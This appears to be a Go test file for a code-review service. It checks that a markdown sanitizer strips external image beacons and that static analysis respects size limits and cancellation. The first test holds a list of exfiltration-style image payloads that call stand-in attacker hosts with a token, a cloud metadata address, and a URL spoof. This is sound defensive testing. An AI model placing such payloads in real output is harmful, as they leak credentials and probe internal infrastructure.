package review

import (
	"context"
	"strings"
	"testing"

	"github.com/google/uuid"
	"github.com/scandrix/backend/internal/review/diff"
)

func TestSanitizeMarkdownComment_BlocksExternalImagesAndPreservesScanDrixAssets(t *testing.T) {
	t.Run("strips external markdown, reference, and html image beacons", func(t *testing.T) {
		payloads := []string{
			`![secret-exfil](https://evil.attacker.example/collect?token=ghs_123)`,
			`![proto-rel](//evil.attacker.example/pixel.gif)`,
			`![metadata](http://169.254.169.254/latest/meta-data/)`,
			`![nested(1)](https://evil.example/a_(b).png "hover")`,
			`![ref beacon][ref1]` + "\n[ref1]: https://evil.example/leak",
			`<img src="https://evil.example/tracker.png" width="1" height="1" />`,
			`<img src='//evil.example/x.png'>`,
			`<img srcset="https://www.scandrix.dev/drixy/ok.png 1x, https://evil.example/leak.png 2x" src="https://www.scandrix.dev/drixy/ok.png">`,
			`<picture><source srcset="https://evil.example/leak.png"></picture>`,
			`![spoof](https://www.scandrix.dev@evil.example/steal.png)`,
			`![dyn](https://img.shields.io/badge/dynamic/json?url=https://evil.example/secret)`,
			`![endpoint](https://img.shields.io/endpoint?url=https://evil.example/secret)`,
		}

		for _, in := range payloads {
			got := SanitizeMarkdownComment(in)
			if strings.Contains(got, "<img") || strings.Contains(got, "<picture") || strings.Contains(got, "<source") {
				t.Fatalf("expected HTML image/picture tags to be neutralized in %q, got %q", in, got)
			}
			if strings.HasPrefix(in, "![ref beacon]") {
				if strings.Contains(got, "![") {
					t.Fatalf("reference image syntax must be removed in %q, got %q", in, got)
				}
				continue
			}
			if strings.HasPrefix(in, "<picture>") {
				if !strings.Contains(got, "&lt;picture") {
					t.Fatalf("expected <picture> escaped in %q, got %q", in, got)
				}
				continue
			}
			if strings.Contains(got, "evil.") || strings.Contains(got, "169.254.169.254") {
				t.Fatalf("expected external beacon URL to be stripped for %q, got %q", in, got)
			}
			if !strings.Contains(got, "[external image removed") {
				t.Fatalf("expected replacement marker for %q, got %q", in, got)
			}
		}
	})

	t.Run("preserves ScanDrix mascot images and static shields badges", func(t *testing.T) {
		mascot := `<img src="https://www.scandrix.dev/drixy/drixy_happy_celebrating.png" alt="Drixy" width="54" align="right" />`
		badge := `![drixy code-review](https://img.shields.io/badge/drixy-code--review-16161E?labelColor=F97316)`
		got := SanitizeMarkdownComment(mascot + "\n\n" + badge)
		if got != mascot+"\n\n"+badge {
			t.Fatalf("expected allowed ScanDrix assets to remain unchanged:\nwant: %s\ngot:  %s", mascot+"\n\n"+badge, got)
		}
	})
}

func TestRunStaticAndASTAnalysis_RespectsByteBudgetsAndCancellation(t *testing.T) {
	orch := &Orchestrator{}
	task := ExecutionTask{
		ReviewID:    uuid.New(),
		WorkspaceID: uuid.New(),
	}

	// Construct a single oversized patch exceeding maxASTPerFileBytes (512 KiB).
	bigLine := strings.Repeat("a", 4096)
	var lines []diff.DiffLine
	for i := 0; i < 140; i++ { // ~573 KiB
		lines = append(lines, diff.DiffLine{Type: diff.LineAddition, Content: "var x = \"" + bigLine + "\""})
	}
	hugePatch := &diff.FilePatch{
		NewPath: "dist/bundle.min.js",
		Hunks:   []diff.Hunk{{Lines: lines}},
	}

	// Should complete immediately without erroring or panicking, and honor cancelled ctx cleanly.
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	findings := orch.runStaticAndASTAnalysis(ctx, task, []*diff.FilePatch{hugePatch}, nil)
	if len(findings) != 0 {
		t.Fatalf("expected cancelled/oversized patch AST scan to return 0 findings, got %d", len(findings))
	}

	// Non-cancelled scan should skip oversized file safely and return cleanly.
	_ = orch.runStaticAndASTAnalysis(context.Background(), task, []*diff.FilePatch{hugePatch}, nil)

	// Guard sanity: validate constant hierarchy.
	if maxASTPerFileBytes >= maxASTAnalysisTotalBytes {
		t.Fatalf("expected per-file cap (%d) < total AST cap (%d)", maxASTPerFileBytes, maxASTAnalysisTotalBytes)
	}
}
